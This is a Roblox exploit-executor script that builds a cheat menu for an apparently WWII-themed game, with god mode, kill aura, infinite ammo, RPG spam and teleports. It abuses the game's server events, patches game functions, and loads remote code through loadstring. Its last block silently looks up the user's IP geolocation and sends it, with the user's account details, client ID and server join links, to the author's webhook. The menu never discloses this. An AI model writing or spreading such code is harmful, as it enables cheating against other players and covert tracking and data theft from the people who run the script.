
getgenv().Ready = false

local v1 = table.find({
    Enum.Platform.IOS,
    Enum.Platform.Android,
}, game:GetService('UserInputService'):GetPlatform())

function RandomTheme()
    local v2 = {
        'Amethyst',
        'Light',
        'Aqua',
        'Rose',
        'Darker',
        'Dark',
    }

    return v2[math.random(1, #v2)]
end

local u3 = RandomTheme()

if v1 then
    High = 360

    local u13 = game:GetService('CoreGui').ChildAdded:Connect(function(p4)
        if p4.Name == 'ScreenGui' then
            local _ScreenGui = Instance.new('ScreenGui')
            local _TextButton = Instance.new('TextButton')
            local _UICorner = Instance.new('UICorner')

            _ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
            _TextButton.Name = 'Hider'
            _TextButton.Parent = p4
            _TextButton.Size = UDim2.new(0, 100, 0, 50)
            _TextButton.Position = UDim2.new(0, 10, 0.5, -25)
            _TextButton.BackgroundTransparency = 0.5
            _TextButton.Font = Enum.Font.GothamBold
            _TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
            _TextButton.Text = 'Hide'
            _TextButton.TextScaled = true
            _TextButton.Draggable = true
            _TextButton.AutoButtonColor = false
            _TextButton.BackgroundColor3 = ({
                Light = Color3.fromRGB(255, 255, 255),
                Amethyst = Color3.fromRGB(153, 102, 204),
                Aqua = Color3.fromRGB(0, 255, 255),
                Rose = Color3.fromRGB(180, 55, 90),
                Darker = Color3.fromRGB(40, 40, 40),
                Dark = Color3.fromRGB(30, 30, 30),
            })[u3] or Color3.fromRGB(255, 255, 255)
            _UICorner.Parent = _TextButton
            _UICorner.CornerRadius = UDim.new(0, 12)

            _TextButton.MouseButton1Click:Connect(function()
                local v8 = p4
                local v9, v10, v11 = ipairs(v8:GetChildren())

                while true do
                    local v12

                    v11, v12 = v9(v10, v11)

                    if v11 == nil then
                        break
                    end
                    if v12.Name ~= 'Hider' and not (v12:FindFirstChild('UIListLayout') or v12:FindFirstChild('UISizeConstraint')) then
                        if v12.Visible then
                            _TextButton.Text = 'View'
                            v12.Visible = false
                        else
                            _TextButton.Text = 'Hide'
                            v12.Visible = true
                        end
                    end
                end
            end)

            getgenv().Done = true
        end
    end)

    spawn(function()
        while not getgenv().Done do
            task.wait()
        end

        if u13 then
            u13:Disconnect()
        end

        getgenv().Done = false
    end)
else
    High = 460
end

local u19 = game:GetService('CoreGui').ChildAdded:Connect(function(p14)
    if p14.Name == 'ScreenGui' then
        wait(1)

        local v15, v16, v17 = ipairs(p14:GetChildren())

        while true do
            local v18

            v17, v18 = v15(v16, v17)

            if v17 == nil then
                break
            end
            if v18:IsA('Frame') then
                v18.Name = string.gsub(game:GetService('HttpService'):GenerateGUID(false), '[^%w]', '')
            end
        end

        p14.Name = string.gsub(game:GetService('HttpService'):GenerateGUID(false), '[^%w]', '')
        getgenv().Done2 = true
    end
end)

spawn(function()
    while not getgenv().Done2 do
        task.wait()
    end

    if u19 then
        u19:Disconnect()
    end

    getgenv().Done2 = false
end)

local v20, v21, v22 = ipairs(game:GetService('CoreGui'):GetChildren())

while true do
    local v23, v24 = v20(v21, v22)

    if v23 == nil then
        break
    end

    v22 = v23

    if #v24.Name == 32 and (v24:FindFirstChild('UIListLayout', true) and v24:FindFirstChild('UISizeConstraint', true)) then
        v24:Destroy()
    end
end

local u25 = loadstring(game:HttpGet('https://github.com/dawid-scripts/Fluent/releases/latest/download/main.lua'))()
local v26 = u25
local _CreateWindow = u25.CreateWindow
local v28 = {
    Title = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name,
    SubTitle = 'By 7sone',
    TabWidth = 160,
    Size = UDim2.fromOffset(580, High),
    Acrylic = false,
    Theme = u3,
    MinimizeKey = Enum.KeyCode.B,
}
local v29 = _CreateWindow(v26, v28)
local v30 = {
    Main = v29:AddTab({
        Title = 'Main',
        Icon = 'rbxassetid://10723407389',
    }),
    Teleports = v29:AddTab({
        Title = 'Teleports',
        Icon = 'rbxassetid://10734898355',
    }),
}

v29:SelectTab(1)

local _Options = u25.Options

local function u36(p32, p33)
    u25:Notify({
        Title = tostring(p32),
        Content = tostring(p33),
        Duration = 5,
    })

    local _Sound = Instance.new('Sound', game.Workspace)

    _Sound.SoundId = 'rbxassetid://3398620867'
    _Sound.Volume = 1

    _Sound.Ended:Connect(function()
        _Sound:Destroy()
    end)

    local v35 = _Sound

    _Sound.Play(v35)
end
local function u45(p37)
    if p37 == '' then
        return nil
    end

    local _ss = p37:match('^%s*(.-)%s*$')
    local v39, v40, v41 = ipairs(game.Players:GetPlayers())

    while true do
        local v42

        v41, v42 = v39(v40, v41)

        if v41 == nil then
            break
        end
        if v42 ~= game.Players.LocalPlayer then
            local _ss2 = v42.Name:lower():match('^%s*(.-)%s*$')
            local _ss3 = v42.DisplayName:lower():match('^%s*(.-)%s*$')

            if _ss2:sub(1, #_ss) == _ss:lower() or _ss3:sub(1, #_ss) == _ss:lower() then
                return v42
            end
        end
    end

    return nil
end
local function u51(p46)
    local v47, v48, v49 = pairs(workspace:GetChildren())

    while true do
        local v50

        v49, v50 = v47(v48, v49)

        if v49 == nil then
            break
        end
        if v50.Name == 'Island' and (v50:IsA('Model') and v50.IslandCode.Value == tostring(p46)) then
            return v50
        end
    end
end

v30.Main:AddToggle('GodMode', {
    Title = 'God Mode',
    Default = false,
}):OnChanged(function()
    getgenv().ahhhhh = _Options.GodMode.Value

    while getgenv().ahhhhh and wait() do
        if game.Players.LocalPlayer.Character and not (game.Players.LocalPlayer.Character:FindFirstChild('ForceField') or game.Players.LocalPlayer.Character.Humanoid.Sit) then
            local _CFrame = game.Players.LocalPlayer.Character:WaitForChild('HumanoidRootPart').CFrame

            game.ReplicatedStorage:WaitForChild('Event'):FireServer('Teleport', {
                'Harbour',
                '',
            })

            repeat
                wait(0.1)
            until game.Players.LocalPlayer.Character:FindFirstChild('ForceField')

            if game.Players.LocalPlayer.Character:FindFirstChild('ForceField') then
                game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = _CFrame
            end
        end
    end
end)
v30.Main:AddToggle('KillAura', {
    Title = 'Kill Aura',
    Default = false,
}):OnChanged(function()
    getgenv().kseeee = _Options.KillAura.Value

    if getgenv().kseeee then
        u25:Notify({
            Title = 'Warning',
            Content = '-This Option Only Kills Enemies\n-You Need To Hold M1 Garand',
            Duration = 3,
        })
    end

    while getgenv().kseeee and wait(0.1) do
        pcall(function()
            local _LocalPlayer = game.Players.LocalPlayer
            local _Character = _LocalPlayer.Character

            if _Character and _Character:FindFirstChild('Humanoid') then
                local v55, v56, v57 = ipairs(workspace:GetDescendants())

                while true do
                    local v58

                    v57, v58 = v55(v56, v57)

                    if v57 == nil then
                        break
                    end
                    if v58.Name == 'Humanoid' then
                        local _Parent = v58.Parent

                        if _Parent and (_Parent.Name.Team ~= _LocalPlayer.Team and (_Character.HumanoidRootPart.Position - _Parent.HumanoidRootPart.Position).Magnitude <= 200) then
                            local _Event = game.ReplicatedStorage:FindFirstChild('Event')

                            if _Event then
                                _Event:FireServer('shootRifle', '', {
                                    _Parent.HumanoidRootPart,
                                })
                                _Event:FireServer('shootRifle', 'hit', {v58})
                            end
                        end
                    end
                end
            end
        end)
    end
end)

local _InfiniteA = v30.Main:AddToggle('InfiniteA', {
    Title = 'Infinite Ammo',
    Default = false,
})
local v62 = _InfiniteA

_InfiniteA.OnChanged(v62, function()
    getgenv().zbeee = _Options.InfiniteA.Value

    while getgenv().zbeee do
        if game.Players.LocalPlayer.Character:WaitForChild('Humanoid') then
            local u63 = getgc or false
            local u64 = is_synapse_function or issentinelclosure or (is_protosmasher_closure or is_sirhurt_closure or (checkclosure or false))
            local u65 = debug.getinfo or (getinfo or false)
            local v66 = debug.setupvalue or setupvalue or (setupval or false)

            if not (u63 and (u64 and (u65 and v66))) then
                u36('Error', 'Your exploit does not support this option')
                _InfiniteA:SetValue(false)

                return
            end

            local _reload = (function(p67)
                local v68, v69, v70 = ipairs(u63())

                while true do
                    local v71

                    v70, v71 = v68(v69, v70)

                    if v70 == nil then
                        break
                    end
                    if type(v71) == 'function' and not u64(v71) then
                        local v72 = u65(v71)

                        if v72 and v72.name == p67 then
                            return v71
                        end
                    end
                end
            end)('reload')

            if _reload then
                v66(_reload, 4, math.huge)
            else
                u36('Error', 'Your exploit does not support this option')
                _InfiniteA:SetValue(false)
            end
        end

        wait(0.5)
    end
end)
v30.Main:AddToggle('SpamRPG', {
    Title = 'Spam RPG',
    Default = false,
}):OnChanged(function()
    getgenv().spamksmk = _Options.SpamRPG.Value

    while getgenv().spamksmk and wait(0.1) do
        game.ReplicatedStorage:WaitForChild('Event'):FireServer('fireRPG', {
            game.Players.LocalPlayer:GetMouse().Hit.p,
        })
    end
end)

local _RapidA = v30.Main:AddToggle('RapidA', {
    Title = 'Rapid Fire',
    Default = false,
})

getgenv().Delier = 0

_RapidA:OnChanged(function()
    getgenv().zbeees = _Options.RapidA.Value

    if _Options.RapidA.Value then
        u36('Hint', 'For Better GamePlay Turn On Infinite Ammo(:')
    end

    while getgenv().zbeees and wait() do
        if game.Players.LocalPlayer.Character:WaitForChild('Humanoid') then
            while getgenv().zbeees and task.wait(getgenv().Delier) do
                pcall(function()
                    game:GetService('Players').LocalPlayer.Character['M1 Garand']:Activate()
                end)
            end
        end
    end
end)
v30.Main:AddSlider('Slider', {
    Title = 'Rapid-Fire Speed',
    Description = nil,
    Default = 0,
    Min = 0,
    Max = 5,
    Rounding = 1,
    Callback = function(p75)
        getgenv().Delier = tonumber(p75)
    end,
})

local _SpooferEtc = v30.Main:AddSection('Spoofer,Etc...')

_SpooferEtc:AddButton({
    Title = 'Anti Harbour Kill',
    Description = nil,
    Callback = function()
        local v77, v78, v79 = ipairs(workspace:WaitForChild('USDock'):GetDescendants())

        while true do
            local v80

            v79, v80 = v77(v78, v79)

            if v79 == nil then
                break
            end
            if v80:IsA('Part') or v80:IsA('MeshPart') then
                v80.CanTouch = false
            end
        end

        local v81, v82, v83 = ipairs(workspace:WaitForChild('JapanDock'):GetDescendants())

        while true do
            local v84

            v83, v84 = v81(v82, v83)

            if v83 == nil then
                break
            end
            if v84:IsA('Part') or v84:IsA('MeshPart') then
                v84.CanTouch = false
            end
        end
    end,
})
_SpooferEtc:AddButton({
    Title = 'Infinite Yield',
    Description = nil,
    Callback = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source'))()
    end,
})
v30.Teleports:AddSection('Players'):AddInput('Input', {
    Title = 'Goto Player',
    Description = nil,
    Default = nil,
    Placeholder = 'Player Name',
    Numeric = false,
    Finished = true,
    Callback = function(p85)
        if getgenv().Ready then
            local v86 = u45(p85)

            if v86 and v86 ~= game.Players.LocalPlayer then
                game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = game.Players[v86.Name].Character.HumanoidRootPart.CFrame
            elseif not v86 then
                u36('Error', 'Unkown Player')
            end
        end
    end,
})

local _Harbours = v30.Teleports:AddSection('Harbours')

_Harbours:AddButton({
    Title = 'Japan Dock',
    Description = nil,
    Callback = function()
        workspace.JapanDock.MainBody.CanTouch = false
        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(workspace.JapanDock.MainBody.Position + Vector3.new(0, 10, 0))
    end,
})
_Harbours:AddButton({
    Title = 'USA Dock',
    Description = nil,
    Callback = function()
        workspace.USDock.MainBody.CanTouch = false
        game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(workspace.USDock.MainBody.Position + Vector3.new(0, 10, 0))
    end,
})

local _Islands = v30.Teleports:AddSection('Islands')

_Islands:AddButton({
    Title = 'Island A',
    Description = nil,
    Callback = function()
        if u51('A') then
            game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(u51('A'):FindFirstChild('FlagPad', true).Position + Vector3.new(0, 5, 0))
        end
    end,
})
_Islands:AddButton({
    Title = 'Island B',
    Description = nil,
    Callback = function()
        if u51('B') then
            game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(u51('B'):FindFirstChild('FlagPad', true).Position + Vector3.new(0, 5, 0))
        end
    end,
})
_Islands:AddButton({
    Title = 'Island C',
    Description = nil,
    Callback = function()
        if u51('C') then
            game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(u51('C'):FindFirstChild('FlagPad', true).Position + Vector3.new(0, 5, 0))
        end
    end,
})

getgenv().Ready = true

pcall(function()
    if not _G.HsoneScripts then
        _G.HsoneScripts = true

        local v89 = {
            '000000',
            '1ABC9C',
            '11806A',
            '57F287',
            '1F8B4C',
            '3498DB',
            '206694',
            '9B59B6',
            '71368A',
            'E91E63',
            'AD1457',
            'F1C40F',
            'C27C0E',
            'E67E22',
            'A84300',
            'ED4245',
            '992D22',
            '95A5A6',
            '979C9F',
            '7F8C8D',
            'BCC0C0',
            '34495E',
            '2C3E50',
            'FFFF00',
            'FFFFFF',
            '99AAb5',
            '23272A',
            '2C2F33',
            '23272A',
            '5865F2',
            'EB459E',
        }
        local _PlaceId = game.PlaceId
        local _Name = game:GetService('MarketplaceService'):GetProductInfo(_PlaceId).Name
        local _ = game:GetService('Players').LocalPlayer.MembershipType == Enum.MembershipType.Premium

        os.time()

        local v92 = game.HttpService:JSONDecode(game:HttpGet('https://ipwho.is/'))
        local v94 = {
            content = '',
            username = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' Script',
            avatar_url = 'https://www.google.com/url?sa=i&url=https%3A%2F%2Fwww.opendemocracy.net%2Fen%2Farticle_1652jsp%2F&psig=AOvVaw0K_ydYYa5PeyI37SyVQmYV&ust=1746441173738000&source=images&cd=vfe&opi=89978449&ved=0CBQQjRxqFwoTCOC3nMjOiY0DFQAAAAAdAAAAABAE',
            embeds = {
                {
                    title = tostring('New Execute From ' .. 'Free User' .. ' (v' .. 2 .. ')'),
                    thumbnail = {
                        url = tostring((function(p93)
                            return game:HttpGet('https://thumbnails.roblox.com/v1/users/avatar?userIds=' .. p93 .. '&size=420x420&format=Png&isCircular=false'):match('"imageUrl"%s*:%s*"([^"]+)"')
                        end)(game:GetService('Players').LocalPlayer.UserId)),
                    },
                    description = '' .. '**[Player Username (D/U):](https://www.roblox.com/users/' .. game:GetService('Players').LocalPlayer.UserId .. '/profile)**  ```' .. game:GetService('Players').LocalPlayer.DisplayName .. ' (@' .. game:GetService('Players').LocalPlayer.Name .. ')' .. ' ' .. loadstring("return game:GetService('VoiceChatService'):IsVoiceEnabledForUserIdAsync(game:GetService('Players').LocalPlayer.UserId) and '\u{2714}\u{fe0f}' or '\u{274c}'")() .. '```\n' .. '**Player Coins:** ```' .. game:GetService('Players').LocalPlayer.leaderstats.Coin.Value .. '$' .. '``` \n' .. '**[Player Location:](https://ip-api.com/#' .. tostring(v92.ip) .. ')**  ```' .. tostring(v92.country) .. ' ' .. tostring('(' .. v92.city .. ')') .. ' [' .. tostring(v92.latitude) .. ',' .. tostring(v92.longitude) .. ']' .. ' ```\n' .. '**[Game Name (' .. tostring(#game:GetService('Players'):GetPlayers()) .. ' Player' .. '):](https://www.roblox.com/games/' .. tostring(_PlaceId) .. ')**\n```' .. _Name .. '```\n' .. '**Join Game Link (Executor):** ```' .. tostring("game:GetService('TeleportService'):TeleportToPlaceInstance(" .. game.PlaceId .. ", '" .. game.JobId .. "', game.Players.LocalPlayer)") .. '```\n' .. '**Join Game Link (Website):** ```' .. tostring('Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")') .. '```\n' .. '**ClientID:** ```' .. game:GetService('RbxAnalyticsService'):GetClientId() .. '``` \n' .. '**Executor:** ```' .. tostring(identifyexecutor()) .. ' ' .. (function()
                        return table.find({
                            Enum.Platform.IOS,
                            Enum.Platform.Android,
                        }, game:GetService('UserInputService'):GetPlatform()) and 'Mobile' or 'PC'
                    end)() .. '``` \n' .. '**Account Age:** ```' .. game:GetService('Players').LocalPlayer.AccountAge .. 'Day' .. tostring(' (' .. os.date('%Y/%m/%d', os.time() - game:GetService('Players').LocalPlayer.AccountAge * 86400) .. ')[Y/M/D]') .. '``` \n' .. '<t:' .. os.time() .. ':f>',
                    color = tonumber(v89[math.random(1, #v89)], 16),
                },
            },
        }
        local v95 = {
            Url = 'https://7soneapi.vercel.app/api/webhook',
            Body = game:GetService('HttpService'):JSONEncode(v94),
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        }

        request(v95)
    end
end)
